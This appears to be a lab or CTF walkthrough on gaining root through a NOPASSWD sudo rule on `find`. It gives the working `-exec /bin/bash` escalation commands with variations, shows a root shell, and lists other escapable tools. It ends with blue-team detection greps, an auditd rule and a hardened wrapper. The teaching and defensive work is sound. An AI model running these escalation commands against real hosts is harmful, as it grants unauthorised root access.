# C03 · Station A — NOPASSWD on `find` (GTFOBins) · ★☆☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Next:** [[C03-Station-B-Writable-Sudo-Script]]
> **Host:** `hollow-dmz-01` · **Target binary:** `/usr/bin/find` (root-owned, 0755, NOT SUID)
> **In one line:** `find`'s `-exec` flag runs any command once per match — and sudo runs `find` as root, so `-exec`'s command runs as root too.

> **Jargon kit — skim this once:**
> - **sudo** — a program that lets a chosen user run a chosen command as someone else (usually root). It reads a policy file (`sudoers`) to decide yes/no, then transitions UID and runs the command.
> - **sudoers** — the policy file (`/etc/sudoers` plus anything dropped into `/etc/sudoers.d/`). Each rule says *who* may run *what command* as *whom*, and whether a password is required.
> - **`NOPASSWD`** — a sudoers tag that waives the password prompt. The user calls `sudo <cmd>` and sudo runs it immediately.
> - **`-exec` (find flag)** — a documented `find` option: *"for every file I match, run this command, substituting `{}` for the filename"*. It is a general-purpose command runner that lives inside `find`.
> - **`-maxdepth 0` (find flag)** — tells `find` not to descend into any directory; it only "matches" the starting path itself. Used here as the shortest trick to force exactly one match.
> - **GTFOBins "Sudo" column** — [GTFOBins](https://gtfobins.github.io/) is a public catalogue of Unix tools with documented privilege-escalation tricks. Each tool has columns for the contexts the trick works in (SUID, Sudo, Capabilities, …). The "Sudo" column is the lookup for *"this tool shows up under NOPASSWD — now what?"*.

Sudo's cousin of [[C01-Station-A-GTFOBins-find]]: same binary (`find`), same `-exec` trick, same GTFOBins recipe — different trigger (sudo instead of the SUID bit). **The #1 sudo-privesc bug on CTF boxes and in real audits.** If a user can sudo a general-purpose tool that has a documented GTFOBins "Sudo" entry, the game ends in one command.

---

## 1. Mission brief

BlackReef intel: Hollow's ops team let an engineer run `find` as root "to help with log cleanup". Nobody updated the rule when the engineer left. You're the engineer now.

---

## 2. Recon

Log in and ask sudo what it will let you do:

```bash
ssh labuser1@target-sudo        # password: password123
sudo -l
```

Expected:

```
Matching Defaults entries for labuser1 on hollow-dmz-01:
    env_reset, mail_badpass, secure_path=..., use_pty, env_keep+="LD_PRELOAD"

User labuser1 may run the following commands on hollow-dmz-01:
    (ALL) NOPASSWD: /usr/bin/find
    (ALL) NOPASSWD: /opt/admin/backup.sh
    (ALL) NOPASSWD: /usr/sbin/rtr-health
    (ALL) NOPASSWD: /usr/bin/cat /var/log/app/*.log
    (ALL) NOPASSWD: /opt/admin/add-contact.sh *
```

Five rules; one for each station. Read the first one token by token:

| Token | Meaning |
|---|---|
| `(ALL)` | Run as any target user. Default target is root. |
| `NOPASSWD:` | No password prompt — call sudo and it works. |
| `/usr/bin/find` | The exact command path. No argument restriction. |

**Any arguments**, as **root**, **no password**. That is the whole surface.

Confirm the binary is a plain `find`:

```bash
labuser1@target-sudo:~$ ls -l /usr/bin/find
-rwxr-xr-x 1 root root ... /usr/bin/find         # root-owned, 0755, no 's' → NOT SUID
labuser1@target-sudo:~$ file /usr/bin/find
/usr/bin/find: ELF 64-bit LSB pie executable, x86-64, dynamically linked, ...
```

Nothing special. The SUID bit isn't needed — sudo supplies the privilege.

---

## 3. The flaw

**`find` carries `-exec`, which runs an arbitrary command once per match — and `sudo /usr/bin/find` runs `find` as root, so the `-exec`'d command runs as root. Sudo's policy match is textual; it never inspects what the arguments mean.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>sudo /usr/bin/find /tmp<br/>-maxdepth 0 -exec /bin/bash \;"] --> B["<b>sudo</b>: checks sudoers"]
    B --> C{"Is /usr/bin/find<br/>a NOPASSWD command<br/>for labuser1?"}
    C -->|"YES"| D["<b>sudo</b>: setuid(0); setgid(0)<br/>execve('/usr/bin/find', argv, env)"]
    D --> E["<b>find</b> (root) walks<br/>starting path /tmp<br/>maxdepth 0 → 1 match: /tmp itself"]
    E --> F["<b>-exec fires</b><br/>fork(); execve('/bin/bash', …)"]
    F --> G["<b>/bin/bash (root)</b><br/>interactive prompt<br/>cat /root/flag.txt"]
    style C fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style F fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style G fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

> **The payoff step is F.** Sudo already made `find` a root process. The moment `find` reaches its one match, `-exec` forks and `execve`s whatever argv you pointed it at — and the kernel never resets any UID, because sudo had already set real = effective = saved UID = 0. The child bash is simply root.

### The surprise, side-by-side

```bash
# BEFORE — same -exec trick without sudo. find runs as labuser1, so -exec's bash is labuser1 too.
labuser1@target-sudo:~$ /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash \;
labuser1@target-sudo:/tmp$ id
uid=1001(labuser1) gid=1001(labuser1) groups=1001(labuser1)       # ← no privilege

# AFTER — add sudo. Identical argv. find is root → -exec's bash is root.
labuser1@target-sudo:~$ sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash \;
root@hollow-dmz-01:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
root@hollow-dmz-01:/tmp# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

The only thing that changed between the two runs is who ran `find`. Whatever `-exec` spawns inherits that identity.

### Full commands

**1. Fire it.**

```bash
sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash \;
```

Flag by flag:

| Token | What it does |
|---|---|
| `sudo` | Transition to root (NOPASSWD, no prompt). |
| `/usr/bin/find` | Absolute path. Keeps the sudoers match honest. |
| `/tmp` | Starting directory for the search. Any readable path works. |
| `-maxdepth 0` | Match only the starting path itself; don't descend. Forces exactly one match, so `-exec` fires exactly once. |
| `-exec /bin/bash \;` | For that one match, fork and run `/bin/bash`. |
| `\;` | **Not `;`.** The backslash stops the shell eating the semicolon as a command separator; `find` needs to see a literal `;` as the end of the `-exec` clause. |

**2. Variations that work just as well.** Any way to produce a single match is fine — `find` doesn't care *what* matches, only that something does:

```bash
sudo find . -maxdepth 0 -exec /bin/bash \;
sudo find /etc/passwd -exec /bin/bash \;
sudo find / -name passwd -quit -exec /bin/bash \;
```

**3. No `-p` needed — and why that matters.** Unlike the SUID shell tricks in Chapter 01 (where you have to type `bash -p` to keep root), sudo had already called `setuid(0); setgid(0);` before it `execve`'d `find`. Real = effective = saved UID = 0 already. The spawned bash has no mismatch to reset, so plain `/bin/bash` stays root. SUID-launched bash, by contrast, has real UID = 1000 and effective = 0, and drops effective back to 1000 unless called with `-p`. Sudo avoids that split entirely.

---

## 5. Why it works

**One-line mechanic:** sudo transitions to root cleanly; `find` runs as root; `-exec` reaches arbitrary code; sudo's policy match never looks inside the arguments.

Three facts stack:

1. **Sudo transitions to root cleanly.** When the policy says yes, sudo calls `setuid(0); setgid(0);` (the system calls that change the process's user and group to root), then uses `execve` (the system call that replaces the current process with a new program) to launch the target. The target starts life with real UID = effective UID = 0.
2. **`find`'s `-exec` is a general-purpose runner.** Documented behaviour: for each match, `find` calls `fork` (make a child process) and then `execve`s the argv following `-exec` (ending in `\;` or `\+`). The child inherits the parent's UID — root.
3. **Sudo does not inspect arguments.** Its policy question is *"is `/usr/bin/find` an allowed command for labuser1?"* It doesn't know — and couldn't know without a semantic parser for every tool on earth — that `-exec` reaches arbitrary code.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | `sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash \;` |
| 0 | sudo | sudoers says yes; `setuid(0); setgid(0); execve("/usr/bin/find", argv, env)` |
| 0 | find (root) | reads argv; one match (`/tmp` with `-maxdepth 0`); `fork` + `execve` `/bin/bash` |
| 0 | /bin/bash (root) | interactive prompt; `cat /root/flag.txt` → flag |

---

## 6. Pitfalls

### 6a. `\;` vs `;`

```bash
sudo find /tmp -maxdepth 0 -exec /bin/bash ;      # wrong — the shell eats the ;
# find: missing argument to `-exec'
```

The shell parses `;` as a command separator **before** `find` ever sees it. Escape it (`\;`) or quote it (`';'`) so `find` receives the literal semicolon that ends its `-exec` clause.

### 6b. `-exec cmd {} \;` vs `-exec cmd \;`

If you include `{}` in the `-exec` clause, `find` substitutes the matched path there. Harmless for our purposes; when the "command" is `bash`, no argument is needed at all.

### 6c. GTFOBins has dozens of these

Don't memorise a list — bookmark [GTFOBins](https://gtfobins.github.io/). The same pattern (a `-exec`-style flag, a `-c` option, a `!shell` escape, a plugin loader) exists for `awk`, `vim`, `less`, `nano`, `man`, `env`, `sed`, `perl`, `python3`, `tar`, `unzip`, `ruby`, `gdb`, and many more. Any one of them in NOPASSWD = root in one command.

### 6d. "But it's just `find`!"

That's the admin's mistake, not yours. `find`, `awk`, `less`, `vim` are **not** innocent system tools from a privilege-boundary point of view — they are general-purpose runtimes with documented shell escapes. Never grant sudo on any of them.

---

## 7. Blue team: detect

Enumerate every sudoers rule and flag GTFOBins binaries:

```bash
for b in find awk vim less nano man env sed perl python3 tar unzip ruby \
         gdb ftp mysql dpkg apt wget curl git tee xxd zip 7z; do
  grep -RHnE "NOPASSWD?:[[:space:]]*(.*/${b}([[:space:]]|$))" \
       /etc/sudoers /etc/sudoers.d/ 2>/dev/null
done
```

- `-R` recurses into `/etc/sudoers.d/`.
- `-H -n` prints each hit's file and line.
- `-E` turns on extended regex so `|` works.
- The pattern catches the binary name at a word boundary so `/usr/bin/find`, `/bin/find`, and a bare `find` all match.

Any match is a finding: a sudo rule that hands any one of these tools to a user hands them root.

**Runtime** — auditd (the Linux audit daemon, which logs system calls to a central file for later review): alert on `execve` with `euid=0` where the executable is on the GTFOBins list. A `find` or `awk` running as root inside a user session is almost always wrong.

```
-a always,exit -F arch=b64 -S execve -F euid=0 -F exe=/usr/bin/find -k root_gtfo
```

Review hits with `ausearch -k root_gtfo`.

---

## 8. Blue team: fix

**Immediate — drop the rule:**

```bash
sudo rm /etc/sudoers.d/rtr-a-find
```

**Structural:**

- **Never grant sudo on a general-purpose tool.** Grant it on a specific wrapper that does exactly one thing, with input validated and the dangerous path hardcoded.
- Prefer **file capabilities** — `setcap cap_dac_read_search+ep /path/to/wrapper` grants just the "bypass file-read permission checks" power, no shell, no argument surface — over sudo for narrowly-scoped privileges.
- If `find` really must be sudo'd for a legacy workflow, scope it harshly: require a specific starting path, and wrap it in a script that strips `-exec`, `-execdir`, `-fprintf`, `-delete`, and `-fls` from argv before invoking the real `find`.

Example hardened wrapper that still lets ops search for a filename:

```bash
#!/bin/bash
# /usr/local/sbin/safe-find.sh — only accepts a filename pattern.
set -euo pipefail
pattern=$1
[[ $pattern =~ ^[A-Za-z0-9._-]+$ ]] || { echo "bad input" >&2; exit 2; }
exec /usr/bin/find /var/log -name "$pattern"
```

Grant sudo on `/usr/local/sbin/safe-find.sh` instead. `-exec` is unreachable from argv.

---

## 9. What you learned

- **Sudo on a general-purpose tool is sudo on `/bin/bash`.** `find`, `awk`, `vim`, `less`, `nano`, `env`, `man`, `sed`, `perl`, `python3`, `tar`, `unzip`, `ruby`, `gdb` — all have documented GTFOBins "Sudo" entries that reach code execution. Memorise the *pattern*, not the list: any tool with `-exec`, `-c`, a `!` escape, or a plugin loader is a candidate.
- **`sudo -l` is step zero on every box.** Before anything else, ask sudo what it'll let you do. On this box the answer is five independent root paths; on a real target it might be one — and that one is often enough.
- **Sudo's policy match is textual, not semantic.** Sudo cannot know that `find -exec` reaches code. Defenders have to know it for sudo.
- **No `-p` needed with sudo.** Sudo sets real = effective = saved UID = 0 before `execve`. The child shell has nothing to "drop", so plain `/bin/bash` stays root — contrast the SUID world of Chapter 01 where `-p` is mandatory.
- **The habit:** when you spot a GTFOBins binary in `sudo -l`, read the exact command spec first. If there's no argument restriction (or the restriction is cosmetic), the one-command exploit works as written. Otherwise, think about whether the restriction leaves a shell-escape reachable (hint: it almost always does). See [[SUID-Privesc-Reference]] for the SUID flavour of the same bug.

---

> Next: [[C03-Station-B-Writable-Sudo-Script]] — the sudoers entry is locked down. The *script it runs* is not.
> Related: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]] · [[Glossary]]
